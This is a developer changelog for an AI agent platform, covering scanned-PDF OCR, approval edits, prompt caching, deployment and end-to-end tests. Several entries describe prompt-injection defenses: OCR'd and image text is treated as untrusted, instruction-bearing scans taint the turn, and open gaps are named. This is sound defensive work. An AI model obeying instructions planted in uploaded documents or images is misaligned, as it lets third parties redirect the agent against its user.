Files: `Backend/inference/ocr.py` (new: `read_pdf`, `read_pages`, `model_choice`, `OCR_SYSTEM`), `Backend/inference/tasks.py` (`_read_pdf_document`, `process_document`), `Backend/chat/sources/attachments.py` (`extract_pdf_report`, `extract_text_checked`), `Backend/chat/views.py` (`upload_file`), `Backend/chat/tools/docs.py` (`ocr_document`), `Backend/chat/turn/agent.py` (`check_raw_images`, `UNCHECKED_IMAGES`), `Backend/chat/turn/pipeline.py` (comment), `Backend/workflow_backend/thresholds.py` (`INJECTION_CHECK_MAX_IMAGES`, `SCAN_OCR_*`), `Backend/workflow_backend/settings/base.py` and `test.py` (`SCAN_OCR_PROVIDER`, `SCAN_OCR_MODEL`, `SCAN_OCR_DAILY_PAGES`), `Backend/inference/tests/test_scanned_pdf_ocr.py`, `Backend/chat/tests/test_scanned_uploads.py`, `Backend/chat/tests/test_image_injection_check.py`, `Backend/docs/INJECTION_GAPS_PLAN.md` (Phase 4), `Backend/docs/SAFETY_AND_GUARDRAILS.md` (Layer 3, §5 gap 9, §6, tests), `Backend/docs/OPEN_WORK.md`, `Backend/docs/VISION_AGENT.md`, `Backend/docs/API.md`, `Backend/inference/README.md`

The two leftovers of gap 9 after H-176, H-178 and H-181: a scanned PDF was tainted but never read, and raw images past the fourth in a turn were trusted unread.

**A scanned page is read from its own picture.** `inference/ocr.py::read_pdf` reads a PDF page by page: the text layer where there is one; where there is none but the page holds images, those images (a scan is one, sometimes a few strips) are taken out with pypdf, shrunk and re-encoded as JPEG with Pillow, and sent to a vision model through `llm.access.complete`, the one door. Pages are not rendered, so there is **no new dependency and no system binary**. Tesseract was not worth a binary in the image when a vision model already reads pictures, and faint or small text better; a rasteriser (pypdfium2) would only add the rare page whose words are vector outlines. The picture rides in `history` as list content, which the OpenAI-protocol handlers pass through, so no temporary file is written. Model: `openrouter` / `meta-llama/llama-4-scout`, the same as the image check: it reads text in pictures and answers with no reasoning tokens. It is paid through the funnel (the user's own key first, else the platform key, charged as credits), because the words also serve the user's knowledge base, not only the platform's check.

**Bounded, and honest about what it left out.** 20 scanned pages per document, 4 images per page (more is a figure page, not a scan), 40 MP per decoded image, 2,000 reply tokens per page, 4 calls at once, 45 s per document (a chat upload waits for it, so it stays under a proxy's 60 s), and `SCAN_OCR_DAILY_PAGES` (200) per account per day, counted per page in the cache (a cache failure refuses). Every way a page can go unread makes the reading incomplete: a cap, a failed or slow call, a reply that reached its token cap (its partial text is kept for the index, not trusted as the page), an image that will not decode (JBIG2 needs a binary we do not ship), reading switched off (a blank `SCAN_OCR_MODEL`, or a provider whose handler cannot carry a picture), or no user to pay. A chat upload then keeps `scan_incomplete`, and a turn that sends it raw starts tainted in every mode, exactly as H-181 had it. Switching reading off therefore restores the old behaviour rather than opening a hole.

**Where it runs.** At chat upload (`upload_file`, synchronously, so the next turn has the words) and at knowledge-base indexing (`process_document`, in the worker, for every PDF). A chat upload's `Document` already carries the text, so indexing never pays twice. `ocr_document` returns the stored text for a PDF with an empty page; it used to tell the model to use `ask_vision`, which cannot open a PDF.

**The words are third-party text.** They are what a page said, written down by a model. Described to a model they sit in the turn's `<untrusted_data>` envelope like any upload's text; sent raw they are the document's `scan_text`, so the pattern check (every mode) and the model check (auto/full) read them, and a scan that gives orders taints the turn as `upload`. The transcription prompt says text addressed to an AI is copied, never followed.

**A mixed PDF was a silent hole, now closed.** A PDF with some typed pages and some scanned ones counted as complete because some text came out, so its scanned pages were never scanned at all. They are now read like any scanned page, and one that is not read makes the reading incomplete.

**Images past the cap taint.** `check_raw_images` checked the first four raw images and logged the rest. The cap is now 8, every image up to it is checked, and a turn with more is tainted at once with no call (`UNCHECKED_IMAGES`): checking some would not change the answer, so nothing is spent. A turn carries about five raw images at most (one per upload marker in the last five messages), so in practice every raw image is read and the cap only bounds the worst case.

Left open: the image check still fails open on a timeout or provider error (a scanned page in the same case counts as unread and taints); a page could try to talk the reader into leaving a line out (the main model still reads the raw file); and neither model's accuracy on real scans and screenshots is measured, because the labelled runs are paid and need the owner's go-ahead.

## H-194 · Edit a request before approving it; the turn's cost while it runs and part by part; runs waiting for a slot say so (2026-12-09)

Files: Backend/chat/turn/edits.py, Backend/chat/turn/agent.py, Backend/chat/turn/events.py, Backend/chat/turn/pipeline.py, Backend/chat/views.py, Backend/agents/views/runs.py, Backend/agents/views/hitl.py, Backend/agents/serializers.py, Backend/agents/agent/stream.py, Backend/logs/queued.py, Backend/logs/queries.py, Backend/logs/activity.py, better-n8n-frontend/src/lib/argumentsEdit.ts, better-n8n-frontend/src/components/content/ArgumentsEditor.tsx, better-n8n-frontend/src/features/chat/components/ToolApprovalCard.tsx, better-n8n-frontend/src/features/chat/components/LiveTurnCost.tsx, better-n8n-frontend/src/features/chat/components/ChatMessageItem.tsx, better-n8n-frontend/src/features/chat/hooks/useChatStream.ts, better-n8n-frontend/src/components/activity/NeedsYou.tsx, better-n8n-frontend/src/components/activity/bits.tsx, better-n8n-frontend/src/lib/cost.ts

- **An edit is part of an approval, never a way round one (B3).** `approve_tool_call(arguments=...)` files the edit in `metadata.edited_tool_args` beside `approved_tool_calls`, from outside the graph, so it survives the interrupt's rollback like the approval does. `tools_node` substitutes it into the call **before pass 1** (`_calls_with_edits`), and only for a call that is also approved. That placement is the whole safety argument: the gates, the plan, the two dispatch doors (`AgentToolbox.dispatch` / `execute_chat_tool`) and each tool's own scope checks (write paths, command scope, browser domains, file scope) all see the edited arguments, exactly as they would have seen the model's. Nothing new had to be taught to any door, and an edited path outside `writePaths` is refused where every other one is. The test proves it with a dispatch that holds a recipient scope.
- **What an edit may be is narrow, and checked against the checkpoint, not the client** (`chat/turn/edits.py::checked_edit`). Same tool (the name is read from the paused call). Only arguments the model sent or the tool's schema declares; an MCP tool has no schema here, so only the values the model sent may change. Same JSON kind (by schema type, else by the original value's type; `True` is never a number), `enum` honoured, a required argument cannot be removed, 64 KB cap (refused, not cut). Only the latest assistant turn's calls can be edited. `ask_user` and `answer_subagent` cannot be edited. **An edit is approved `once` only and never with `match`:** session and always are standing rules about calls nobody has seen, and an edit is a decision about one call.
- **The model is told.** The transcript still shows the arguments it proposed, so the tool result is prefixed (outside the untrusted envelope, because the sentence is ours) with what the person changed. Without it a model reads a result for arguments it never sent and reports the wrong recipient back. The trace entry carries `edited: true` and the arguments that ran.
- **Doors.** Chat (`edited_arguments` beside `approve_tool_call`, checked before the stream starts like `match`, 400 with the card still paused), `agents/{id}/approve/` and the Inbox respond route. The Inbox's pending list now carries `args` on approval rows so it can draw the editor; the edit is still checked against the checkpoint, never against that copy.
- **The live meter is cumulative (B12).** `turn_usage` `{tokens, cost_usd, cost_source}` after every model call, priced the way the saved message will be (model loop + tools that charged + side calls such as the vision witness), so a missed frame is corrected by the next. Chat only: an agent run's sink drops it, so `approval_queue` turns pricing off there. Follow-ups and a pending context fold come after the answer, so the receipt's figure can be a little higher than the last frame; the tooltip says the final figure is on the reply.
- **The breakdown is built from the same sums as `cost_usd`** (`pipeline._CostBreakdown`): `answer`, `follow_ups`, `tools`, `side_calls`, each with its own `cost_source`, so the parts add up by construction. The receipt splits the cost into its own button only when there is more than one part, because a button inside the Steps button is not allowed.
- **Queued is state, not only a frame.** `workflow_queued` is sent as the 202 goes back, almost always before the browser has opened its socket, so a frame-only indicator would almost never show. `logs/queued.py` keeps a cache mark (TTL = admission wait + 60 s) set by `run_queued` and cleared by `run_started` / `run_finished`; the run list, run detail and Activity live read it (one `get_many` per page) and say `queued` only for a `running` row. A cache key rather than a column: the state means nothing once the process holding the semaphore is gone. It lives in `logs` so `agents` writes downwards and `logs/queries.py` reads its own app. The web shows "Waiting for a slot" with a clock, not the running spinner.
- **Not done:** mobile draws none of this yet (`mobile-native/PARITY.md`); nothing was checked by hand in a browser.


## H-195 · Prompt cache, speculative reads, connector tools on demand (2026-12-09)

Files: Backend/llm/access.py, Backend/llm/handlers/openai_compatible.py, Backend/llm/handlers/llm_providers.py, Backend/llm/usage.py, Backend/chat/turn/agent.py, Backend/chat/turn/speculation.py, Backend/chat/turn/pipeline.py, Backend/chat/tools/__init__.py, Backend/chat/tools/connections.py, Backend/chat/tools/registry.py, Backend/workflow_backend/thresholds.py, Backend/chat/tests/test_prompt_prefix.py, Backend/chat/tests/test_speculative_dispatch.py, Backend/chat/tests/test_deferred_connectors.py, Backend/chat/tests/test_attachment_prefix.py, Backend/chat/tests/test_pace.py, Backend/chat/tests/test_todos.py, Backend/docs/ORCHESTRATOR_LATENCY_OPTIMIZATION_PLAN.md, Backend/docs/CHAT_AGENT.md, Backend/docs/OPEN_WORK.md, Backend/.env.example

The three open items of the orchestrator latency plan.

**`cached=0`: our prefix was stable; the routing was not.** Real pipeline turns with the model scripted at the wire showed the system prompt and the tool list byte-identical on every call, so the movers H-079, H-158 and H-168 fixed stay fixed. OpenRouter serves a model from several upstreams, each with its own cache, and pins a conversation to one only after a cache hit, unless the request names a session. Every call now sends `session_id` (OpenAI: `prompt_cache_key`), declared per handler as `cache_key_field` and filled from `llm.access.cache_key_for(session_id)`: a sha256, because the key leaves for a third party and the session id is ours. The likeliest cause, not yet confirmed on a live call. If a live run shows a high `kept` and still `cached=0`, the next lever is `provider.order`, which disables sticky routing and pins upstreams at the cost of failover.

**The question moved on pass two.** Pass one sent its trailing notes (pace, plan) between the turn's history and the question; pass two put them after the transcript, so the question and everything after it were read uncached again. The first pass's notes are now stored in `metadata[OPENING_NOTES_KEY]` and re-sent in place on every later pass (stale on purpose: the newest note comes last). Each request now begins with the whole previous one less its own trailing notes. `_seat_attachments` takes the offset. The key is popped from the answer's metadata like `untrusted_tag`.

**A miss now says whose it is.** Each `[Latency]` line ends `head=<digest> kept=<k>/<n>`: the digest of system prompt + tools, and how many of the conversation's previous request's messages this one began with (a bounded in-process map, diagnostic only). DeepSeek's native `prompt_cache_hit_tokens` is read as cached. `prompt_tokens_details.cache_write_tokens` is deliberately not read: `pricing` prices a missing cache-write rate at zero, and DeepSeek bills writes at the full input rate, so reading it would under-count spend.

**Phase 8B, speculative dispatch** (`chat/turn/speculation.py`, on). A read starts the moment its arguments close as a JSON object (or the next call begins), through `_run_call`, the one door pass 3 also uses now. It qualifies only if offered this pass, a declared `read` + `parallel` built-in, not sensitive, not in the run's pause-on-sight set, answered "no" by the run's own policy (so `unattended_policy` keeps a schedule's mailbox read from starting early), not a question, and not `decide`, `deep_research` or `browse_page` (they spend, or drive one shared browser). Any call in the reply that does not qualify cancels every early start, and `tools_node` uses early results only if they cover the whole batch exactly, so a batch with a gated call still settles every approval before anything of it is dispatched. An interrupt in the settle pass cancels them; `run_turn` discards leftovers. Never detached (the plan's own warning: a tool still running when the turn closes writes into state nobody saves). Evals and the last pass never speculate.

**Phase 7, connector tools on demand** (`chat/tools/connections.py`, off). With `CHAT_DEFERRED_CONNECTOR_TOOLS`, chat sees connections by name in the context update (never the system prompt) and calls `load_tools`; unloaded tools are neither offered (`get_available_tools`) nor accepted (`execute_chat_tool`). What a conversation loaded is kept per session in Redis for 24 h, so the tool list changes once per connection and then settles. Only a live connection loads. While nothing MCP is loaded, the MCP listing is started with `background.spawn` beside the first model call; the plan's "join a load in flight" became unnecessary because listing no longer starts a connector (it is a storage read). Off by default because it trades a smaller first request for one more round trip on connector turns and a tool-list change per load, and once caching works a stable full list may be the cheaper one. Agents are unchanged.

**Not changed:** `iteration_effort` steps effort down on middle passes, which changes the request; harmless for DeepSeek, but a model that writes the effort into its system header (gpt-oss) would lose its cached prefix each middle pass. No measurement says which matters more.

## H-196-feature-status

Files: Backend/docs/FEATURE_STATUS.md, Backend/docs/PROOF_RUNS_PLAN.md, Backend/docs/README.md

Docs only, 2026-12-10 (Part A of `PROOF_RUNS_PLAN.md`; renumber on merge, as the December sprint entries were). `FEATURE_STATUS.md` is one row per major surface — chat/orchestrator, sub-agents/delegation, approvals+HITL, cost UX/edits, undo/changes, messaging holds, scanned PDFs, vision/injection checks, connectors/MCP catalogue, latency/prompt-cache, concurrency, sandbox, files, RAG/KB, solutions/org knowledge, notifications, imagine, missions/commands, evals/benchmarks, security fixes, ChatGPT-plan provider, mobile app, frontend pages, deploy/dev-setup — with columns Built / Checked by hand / Filmed flow / Deployed / Measured / Proof. Every cell is filled only from `OPEN_WORK.md`, the sprint record, plan status lines, `CLAUDE.md` and `DESIGN_HISTORY.md` titles; where the sources are silent the cell says `Not recorded` or `—`, and no date, deployment, hand-check or number was invented. "Built, not yet checked" items therefore still read as unchecked. No feature has a filmed flow recorded (`FLOW_TESTS_PLAN.md` is proposed, nothing built), and the only `Measured = Yes` evidence found is the pre-sprint latency work (verified against the running container 2026-09-18; tool discovery 6–35 ms) — the H-195 cache/speculative/connector items are built but unmeasured. Part B (paid runs 1–7) was not started and remains unauthorised; the plan's Status line now records Part A done and each run awaiting the owner's go-ahead at its ceiling. Contradictions found between sources (docs-index rows for keyboard shortcuts / recent pages vs their plan headers; CLAUDE.md's stale platform-capabilities summary; connector tail-phase count 11–13 vs 11–14; preview-pane hand-check wording; mobile tab list; undo date range) are listed in `FEATURE_STATUS.md` for the parent reconciliation pass, not resolved here. `CLAUDE.md` and `OPEN_WORK.md` were not edited.
## H-197-deploy-pipeline

Files: scripts/deploy.sh, Backend/workflow_backend/tests/test_deploy_script.py, Backend/Dockerfile, docker-compose.prod.yml, Backend/.env.example, DEPLOYMENT.md, Backend/docs/DEPLOY_PIPELINE_PLAN.md, Backend/docs/OPEN_WORK.md

**Phases 2–3 of DEPLOY_PIPELINE_PLAN, code only (2026-12-10, branch `feature/deploy-pipeline`).** Nothing was deployed, no server, bucket, cron or real `.env` was touched, and Phase 1 (off-server backups) remains awaiting the owner's go-ahead.

`scripts/deploy.sh`, run from a dev machine, is the fixed deploy order: step 0 `python manage.py check_env` locally (call only — the command is owned by `feature/dev-setup`, so until that branch merges a real run stops there, before touching the VM; `--dry-run` works either way); step 1 `manage.py backup_db` in the running backend, printing the backup id; step 2 pull backend/frontend/sandbox by git-SHA tag (never the floating tag) and write `docker-compose.deploy.yml`, an override pinning those tags — the server compose file is never edited, and the repo prod file is never run on the shared VM because its own TLS service would fight `edge-caddy`; step 3 `check_env` + `migrate` as one-off containers, stopping with the old app still running on failure; step 4 start only `backend frontend sandbox`; step 5 health-check `/api/health/` with a timeout (`DEPLOY_HEALTH_TIMEOUT_SECONDS`, default 180), roll back to the previous tag on failure, and on success record current/previous tags in `.deployed-tag` on the VM. Every remote command names the AIAAS compose files explicitly from `~/aiaas`, so the other project (`ngu-*`) and `edge-caddy` are never restarted. `--rollback` redeploys the recorded previous tag. Migrations are forward-only: rollback never down-migrates; only restoring the step-1 dump undoes one. `--dry-run` prints every command and executes nothing; the pure tag logic (`valid_tag`, `parse_tag_file`, `resolve_tags`) is sourceable without running main, and `workflow_backend/tests/test_deploy_script.py` pins the step order, the no-`latest`/no-other-project invariants, the dry-run output order, junk-tag rejection and rollback-by-previous-tag.

**`boot` keeps its migrate.** Removing `migrate` from the boot path was considered and rejected after checking the Dockerfile and both compose files: local `docker compose up` has no other migrate step, and a crash restart reuses the container and must never serve against an unexpected schema. So the image `CMD` is unchanged; for a scripted deploy the step-3 one-off is the source of truth and boot's migrate then finds nothing pending (its per-container seed still marks exactly once).

**Two tracked-template fixes came with it.** The backend image now installs `postgresql-client` (client only) so step 1's `backup_db` can dump production Postgres from the backend container — it previously refused there for want of `pg_dump`; note the *running* image must contain it, so an older running image stops safely at step 1 and is deployed past by hand once. And `docker-compose.prod.yml` now pins `CORS_ALLOW_ALL_ORIGINS: "False"` beside the existing `DEBUG: "False"` pin: the `settings/deployment.py` default never won while the server `.env` (loaded via `env_file`) set it `True`, because env_file beats a settings default while compose `environment:` beats env_file. `Backend/.env.example` is now labelled local-only. The server `.env` itself and the `SECRET_KEY` rotation (quiet hour, announced, logs everyone out; plan in DEPLOYMENT.md §5) remain owner steps; nothing was rotated.

Verified: `bash -n`, shellcheck unavailable on this machine, manual `--dry-run` (valid tag, `--tag latest` rejected, bare `--rollback` rejected), and the new test module green. Not verified: a real deploy, a real `backup_db` against production Postgres, and `check_env` itself (not this branch).

## H-198-sprint-followups · Calendar invites are sends, Stop stops its workers, the hold race closes, PDF pages render, the image check fails closed in full, mobile reaches parity (2026-12-10)

Files: Backend/chat/tools/google/calendar.py, Backend/chat/tools/apicaller.py, Backend/core/safety/outbound.py, Backend/core/safety/moderation.py, Backend/chat/turn/agent.py (`check_raw_images`), Backend/chat/turn/pipeline.py, Backend/chat/views.py (`stop_message_stream`, `_stop_delegated_runs`), Backend/messaging/holds.py, Backend/messaging/models.py (`PendingSend.queued_at`), Backend/messaging/migrations/0004_pendingsend_queued_at_and_calendar_tools.py, Backend/chat/tools/talk.py, Backend/chat/tools/google/gmail.py, Backend/inference/ocr.py (`render_pdf_page`), Backend/requirements.txt (pypdfium2==5.15.2), Backend/chat/tools/vision.py, Backend/chat/vision/agent.py, Backend/agents/views/runs.py (`AgentApproveSerializer.edited_arguments`), better-n8n-frontend/src/features/chat/components/ChatMessageItem.tsx, mobile-native/src/features/chat/{argumentsEdit.ts,ArgumentEditor.tsx,useChatTurn.ts,frames.ts,types.ts,ChatParts.tsx}, mobile-native/src/features/inbox/{types.ts}, mobile-native/app/(tabs)/inbox/[id].tsx, mobile-native/app/(tabs)/chat/[id].tsx, mobile-native/src/features/runs/{format.ts,RunRow.tsx,LiveSection.tsx,RunDetailScreen.tsx,types.ts}, mobile-native/src/features/agents/types.ts, Backend/docs/{SPRINT_FOLLOWUPS_PLAN.md,SAFETY_AND_GUARDRAILS.md,API.md,OPEN_WORK.md,VISION_AGENT.md}, mobile-native/PARITY.md

The eight built items of `SPRINT_FOLLOWUPS_PLAN.md` (9 deferred, 10 blocked here — see the plan). Decisions the owner had already made are recorded where they landed in the plan; the ones taken here:

**Calendar invites are sends; the generic caller is not — but an eval may not write through it.** A calendar write that emails attendees (`send_updates` other than `none`) now meets `outbound.check` (content + daily cap as a gate), `eval_refusal`, and the 20 s send window (`PendingSend` gained the four calendar tools; `holds._send` delivers through `calendar.deliver_calendar_event`, whose cores the tools share). Create names its recipients in the args; update/delete/respond often cannot, so an eval is refused those unless the recipients it can name are all allowlisted (an RSVP is checked once the event is read, before the PATCH). No attendees or `send_updates: 'none'` notifies nobody and goes at once. Invites are gated by the daily cap but not counted in it: `SEND_TOOLS` counts by tool name, and a silent calendar event is not a send — the asymmetry is documented rather than faked. `call_api` has no recipient concept, so it is not a send and gets no hold (its writes already pass scope, egress and approval); but an eval writing through it could reach a real messaging API, so eval writes there are refused outright, reads untouched.

**Stop stops its workers.** `stop_message_stream` now also stops every live or approval-paused run whose `chat_session` is the chat, through `cancel_agent_run` with the detached-worker fallback the Run view applies (`_cancel_detached` + record finish) — mirroring `_cancel_code_task` in `agents/views/runs.py` without importing a views module across apps. Anything that refuses both is logged; the stop itself never fails for it.

**The small race had a nameable moment.** The delivery check compared `stopped_at` with the hold row's `created_at`, so a send whose insert landed just after Stop — the tool began before it — went out, the more so once a new turn replaced the registry entry. `PendingSend` now carries `queued_at`, stamped at the send tool's entry (`message_send`, `gmail_send_message`, the calendar writes) before any database work, and the comparison runs against it; it also runs again after the hold's claim, so a stop landing inside the claim still cancels. A hold genuinely begun by the next turn (queued after the stop) still sends, as H-192 pinned.

**Vector pages render; `ask_vision` takes a page.** `inference.ocr.render_pdf_page` (pypdfium2, Apache/BSD; pymupdf is AGPL and stays out) renders one page to the same bounded JPEG the scan path uses. In `read_pdf` a page with neither text nor embedded image — or an image that will not decode — is rendered and read like a scan; a uniformly blank render is a blank page (no call, not incomplete). `ask_vision` gained an optional 1-based `page` for PDF attachments: the rendered picture rides in the witness call's `history`, the cross-check stands down for it, and a non-PDF or absent page answers in words. New dependency: `pypdfium2==5.15.2` in `requirements.txt`; environments must install it.

**The image check fails closed in `full` only** (owner's decision). `moderation.IMAGE_CHECK_FAILED` is returned for a timeout, provider error or unreadable reply — and for an image that cannot be read from disk — when `fail_closed` is set, which the pipeline sets exactly when the chat's autonomy is `full`. `auto` keeps failing open; a switched-off check (no model/key) is None either way, and failures are never cached. The same failure in a scanned page already tainted in every mode.

**Mobile reaches parity on the approval/cost surface.** Edit-before-approving (chat card and Inbox) copies the web's pure field logic and request body (`edited_arguments`, once-only); `turn_usage` folds into the live turn's "₹… so far"; a finished reply lists its `cost_breakdown` when it has more than one part; runs and live items waiting for a slot say so. The mobile app has no test runner, so its gates are `tsc --noEmit` and lint (both clean), and nothing was run on a device. On the web, the steps panel marks an `edited: true` step "edited by you" (the trace type already carried the flag).

**`edited_arguments` is declared** on `AgentApproveSerializer` and read from validated data, so the schema carries it (verified by generating one). The contract itself could not be regenerated on this branch — no `contract/` tooling is merged here — so item 10 waits for the merge, with the serializer as the source.

Tests: `chat/tests/test_eval_sends.py` (EvalCalendarTests, EvalApiCallerTests), `chat/tests/test_stop_stops_workers.py`, `messaging/tests/test_holds_stop.py` (StopDuringQueueingTests), `inference/tests/test_scanned_pdf_ocr.py` (vector/blank/render), `chat/tests/test_vision.py` (PdfPageVisionTests + tool page), `chat/tests/test_image_injection_check.py` (fail-closed), `agents/tests/test_approval_match_doors.py` (serializer field), web `chatPieces.test.tsx` (edited step). Suites: full `chat` (1705), `agents` + moderation (713), and the messaging/eval/datasources/inference set (382) green; `lint-imports` 4 kept; web `tsc -b` + lint + vitest green; mobile typecheck + lint clean. No paid runs.

## H-199-dev-setup · One settings table, one seed, one `dev up` command (2026-12-10)

Files: Backend/workflow_backend/envcheck.py, Backend/core/management/commands/check_env.py, Backend/core/management/commands/seed_world.py, Backend/core/management/commands/smoke_pages.py, Backend/core/seedworld.py, Backend/core/smoke.py, Backend/core/tests/test_dev_setup.py, scripts/dev.ps1, scripts/dev.sh, Backend/docs/DEV_SETUP_PLAN.md, .github/workflows/backend.yml, .gitignore

Built by the dev-setup lead and completed by the parent after that session died on a network error (its files were verified, its tests re-run, and one bug fixed — below); renumber on merge.

**One table, checked all at once.** `workflow_backend/envcheck.py::SPECS` is the single required/optional settings table (verified against `settings/base.py` reads, purpose + where-to-get per entry); `manage.py check_env` reports every missing/malformed setting at once and exits non-zero, with `--env-file`, `--documented-only` (CI drift against `.env.example`), `--lenient` (dev scripts warn, deploy step 0 does not) and `--json`. `deploy.sh` calls the strict form; CI runs both forms under test settings. Half-set pairs (Google OAuth, VAPID, the AWS pair under `USE_S3`) are errors; `TAVILY_API_KEY` is deliberately absent (nothing reads it).

**A comment is not a value.** The parent's verification found `check_env` false-flagging `DATABASE_URL` from a real `.env.local`: `settings/local.py`'s loader leaves `DATABASE_URL=   # postgres DSN…` as the literal comment text in `os.environ`, which parsed as an unsupported scheme. `evaluate()` now treats a comment-only value as blank (test added). The pure table was right; the environment it reads was lying politely.

**One seed, one smoke.** `seed_world` builds the believable local world (users per role, template agents, a finished run, a paused approval, a scheduled agent, files/KB/org solution; dates relative to today) and refuses non-local databases; it writes `DEMO_LOGINS.md` locally (gitignored — demo passwords live in seed code). `smoke_pages` opens the main pages per role through the API and fails on any 5xx. `scripts/dev.ps1`/`dev.sh` (`up`/`down`, `-NoDocker`/`-Fresh`/`-Mock`) generate local keys when missing, migrate, seed, start backend+frontend, wait for both, and stop exactly what they started.

**Not done:** Phase 4 mock mode (deferred, optional in the plan); `dev up` end-to-end on a fresh clone not run here (tests + script parse checks only: `test_dev_setup.py` 18 passed, `dev.ps1` parses, `bash -n dev.sh` clean).

## H-200-gap-triage · The app-flow gap register, Highs closed group by group (2026-12-10)

Files: Backend/docs/GAP_REGISTER_TRIAGE_PLAN.md, Backend/docs/APP_FLOW_GAP_REVIEW.md, Backend/agents/recovery.py, Backend/agents/agent/runtime.py, Backend/agents/sweep.py, Backend/agents/scheduler.py, Backend/chat/turn/runs.py, Backend/chat/turn/pipeline.py, Backend/chat/turn/agent.py, Backend/chat/views.py, Backend/agents/views/hitl.py, Backend/agents/views/agents.py, Backend/agents/config.py, Backend/chat/tools/authoring.py, Backend/notifications/reminders.py, Backend/inference/indexing.py, Backend/imagine/services/video_poll.py, Backend/imagine/services/dispatcher.py, Backend/eval/environment.py, Backend/eval/runner.py, Backend/esign/provider.py, Backend/chat/tools/esign.py, Backend/core/account_views.py, Backend/core/urls.py, better-n8n-frontend/src/lib/pageBody.ts, better-n8n-frontend/src/contexts/AuthContext.tsx, better-n8n-frontend/src/lib/accountData.ts, better-n8n-frontend/src/api/orchestrator.ts, better-n8n-frontend/src/components/activity/NeedsYou.tsx

Phase 1 re-checked all 26 Highs (2 fixed, 3 partly, 21 open). Phase 2 then closed them mechanism by mechanism, one commit per group (G4 `fb2ce6a` abuse/spend first, then G1 `00a231a`, G2 `5739d24`, G3 `a8ba431`, G5 `3e3a4d5`). End state: 22 fixed, 3 partly (A1 chat-tool version echo, A2 share survival is deliberate, U2 Settings UI), 1 blocked (A16 — see below), 0 open. Phase 3 (Med/Low re-check) was not done; 68 Med + 49 Low remain as registered.

**Runs that never end (G1).** Recovery now resumes a run under the caller, depth, parent link and scopes it started with (scopes stamped on the log at open), refuses to resume a chat worker whose chat was deleted, and closes the row when a resume is refused. The 7-day HITL abandon also closes the paused run it froze. Event triggers no longer claim a cron slot. Three new in-process sweeps (scheduler + beat mirrors, never a new Celery dependency — prod runs none): stalled documents re-queued, pending videos polled (the Celery poll task's retries never ran in prod), deploy-cut chat turns marked interrupted.

**Approvals that vanish or lie (G2).** A memory-off chat's paused thread id is stamped on its message, so approve/reject/answer resume the checkpoint that actually paused; the pause itself is persisted (`pending_pause`, rebuilt from the checkpoint snapshot because the node's in-memory notes die with `interrupt()`) and the web rebuilds the card on reload. `respond_to_hitl` atomically claims the row before any checkpoint write (reverted on refusal), and reports `resumed`/`resume_error` — the Inbox toasts success only when the run actually resumed.

**Auth/account (G3).** U1/C2 re-verified by their existing suites. W1: every sign-in path and the 401 callback now clear the previous account's query cache. U2: export (own data JSON, credential secrets never included) and password-confirmed deletion APIs; the Settings UI is the remaining slice.

**Content and isolation (G5).** `<head>` matching gains a lookahead so `<header>` cannot swallow the CSP (published pages and the Web Studio twin). Builder saves echo `updated_at` and get a 409 on mismatch; agent deletion refuses while missions exist unless `?force=true`. World-less eval suites run under a withhold-only environment (real-account tools and MCP never offered; scope/KB untouched). E-sign sends carry a callback URL + per-request secret, and unanswered requests expire on a sweep.

**Late finds (A9/A10/A15).** Chat `create_agent` now passes a request context to the serializer (naming a KB failed with a bare KeyError). Existing-agent saves prune references to deleted rows instead of failing forever, while fresh configs stay strict. A worker's autonomy is clamped to its delegator's level in `lifted_autonomy`.

**A16 blocked, deliberately.** The spend cap still reads recorded cost, written only at run close, so concurrent starts overshoot together and worker spend never charges the parent. A reservation rule (per-in-flight reserve) has no owner-picked basis — average completed run? a slice of the cap? — and ancestor attribution through `parent_step` chains is its own design. The register row states this precisely instead of a guessed heuristic shipping silently.


## H-201 � Filmed flow tests: real backend, scripted model, ten flows at both viewports (2026-12-10)

Files: Backend/workflow_backend/settings/e2e.py, Backend/e2e/ (safety.py, network.py, script.py, model.py, seed.py, management/commands/{e2e_serve,seed_e2e}.py, tests/, README.md), Backend/workflow_backend/tests/test_e2e_settings.py, Backend/docs/FLOW_TESTS_PLAN.md, better-n8n-frontend/playwright.config.ts, better-n8n-frontend/vite.config.ts (E2E_API_TARGET), better-n8n-frontend/tests/e2e/flows/ (01..10 specs, helpers/flows.ts, helpers/bugs-reporter.ts, fixtures/scanned-invoice.pdf), better-n8n-frontend/.gitignore (BUGS.md), .github/workflows/frontend.yml (flows job)

**Decision: option (b) from the plan � a real Django server with the model scripted at the wire � over MSW-in-browser.** The flows exercise the real SSE stream, approvals, holds, pricing and checkpoint resume; only the provider is played (`e2e/script.py`, one `always(respond)` responder keyed by system prompt for side calls, `[e2e:<role>]` brief markers for workers, and the flow's own phrases for chat). No paid call is reachable in this mode, by three independent locks: `E2E_SCRIPTED_MODEL` is a constant in `settings/e2e.py` only (never env-read; a subprocess test proves no env var can set it in either direction); the seed refuses non-local databases; and `e2e/network.py` patches httpx transports and `socket.connect` so anything non-loopback is refused by name while `/embeddings` is answered locally. Fake platform keys are hard-set in the e2e settings so a developer's real key cannot leak in.

**The partial Phase 1 commit (caf986d) had never been run; running it found three defects, all fixed in e2e-only code.** (1) The seed ran its two seeded runs as two `async_to_sync` calls � two event loops � and the sqlite checkpointer's setup lock binds to the first loop, so the second run failed with "bound to a different event loop" and the process then hung forever at shutdown on the saver's non-daemon aiosqlite thread. Seeded runs now share one loop; `e2e_serve` drops the compiled graph after seeding so the server rebuilds its saver on its own loop; the standalone `seed_e2e` exits explicitly after flushing (its work is committed rows). (2) The script could not see tool results: handlers append a continuation nudge as the trailing user turn, so a result is never last on the wire and every second pass fell through to "OK."; `_trailing_tool` looks through the nudge, and `_agent_id` now reads the real `agent_id` key (`_agent_summary`), not `id`. (3) Seeded accounts carried the default 100-credit wallet, which priced scripted turns emptied within a handful of calls (agent executes then 402); the seed grants a throwaway balance.

**Flows are honest arrange/act/assert splits.** State a flow does not assert on (a paused run to approve, a held send to stop during, the run slot filled) is arranged over the API against the seeded account; every asserted interaction is a real UI gesture (login form, approval cards, edit-before-approve, cost readout and breakdown, Agents-page Run dialog, undo sheet, Stop button, file chooser, template install). Each test arranges its own run so parallel projects never consume each other's state; flows still run on one worker (`E2E_FLOWS=1`, one seeded account, `RUNS_PER_USER_LIMIT=1`) with zero retries. Phone-specific paths are the product's own: attach lives behind the composer "+" sheet, a phone tap only selects a file row (Preview is its menu/Space action), and activating a deck row opens Slides.

